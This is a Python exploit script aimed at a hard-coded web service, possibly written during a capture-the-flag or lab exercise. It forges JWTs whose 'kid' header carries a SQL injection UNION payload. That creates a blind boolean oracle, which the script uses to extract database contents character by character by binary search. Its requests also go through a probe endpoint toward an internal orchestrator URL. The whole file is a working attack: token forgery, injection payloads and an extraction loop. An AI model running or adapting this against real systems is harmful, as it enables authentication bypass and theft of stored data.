import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error
B="http://20.207.193.56:8796"
KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def tok(kid, role="operator", key=KEY, email="agent72@example.com"):
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":email,"role":role,"exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
def raw_probe(kid, url="http://orchestrator:9000/health"):
    t=tok(kid)
    req=urllib.request.Request(B+"/api/probe", data=json.dumps({"url":url}).encode(),
        headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
    try:
        with urllib.request.urlopen(req, timeout=15) as r: return r.status, r.read().decode(errors="replace")[:200]
    except urllib.error.HTTPError as e: return e.code, e.read().decode(errors="replace")[:200]
    except Exception as e: return -1, str(e)[:200]

def oracle(cond, verbose=False):
    kid = f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
    st,b = raw_probe(kid)
    if verbose: print("ORACLE", cond, "->", st, b[:100])
    return st == 200

def test():
    print("case true :", raw_probe("' UNION SELECT CASE WHEN (1=1) THEN 'mykey42' ELSE 'zzz' END -- "))
    print("case false:", raw_probe("' UNION SELECT CASE WHEN (1=0) THEN 'mykey42' ELSE 'zzz' END -- "))
    print("syntax err:", raw_probe("'"))
    print("sqlite_master:", raw_probe("' UNION SELECT CASE WHEN (SELECT count(*) FROM sqlite_master)>=1 THEN 'mykey42' ELSE 'zzz' END -- "))
    print("sqlite_version:", raw_probe("' UNION SELECT CASE WHEN (SELECT count(*) FROM sqlite_master)>=0 THEN 'mykey42' ELSE 'zzz' END -- "))

def expr_len(expr):
    lo,hi=0,512
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"length({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo

def expr_char(expr,i,ordfn="unicode"):
    lo,hi=0,127
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"{ordfn}(substr({expr},{i},1))>{mid}"): lo=mid+1
        else: hi=mid
    return lo

def extract(expr, maxlen=200, ord_lo=32, ord_hi=126, ord_fn="unicode", label=""):
    L=expr_len(expr)
    L=min(L,maxlen)
    print(f"[{label}] len={L} expr={expr}", flush=True)
    out=[]
    for i in range(1,L+1):
        lo,hi=ord_lo,ord_hi
        while lo<hi:
            mid=(lo+hi)//2
            if oracle(f"{ord_fn}(substr({expr},{i},1))>{mid}"): lo=mid+1
            else: hi=mid
        out.append(chr(lo))
        print(f"[{label}] {i}/{L}: {''.join(out)!r}", flush=True)
    return ''.join(out)

def extract_int(expr, lo=0, hi=10**9):
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo

if __name__=="__main__":
    mode=sys.argv[1] if len(sys.argv)>1 else "test"
    if mode=="test": test()
    elif mode=="len": print(extract_int(sys.argv[2]))
    elif mode=="extract": print(repr(extract(sys.argv[2], ord_fn=sys.argv[3] if len(sys.argv)>3 else "unicode", label="x")))
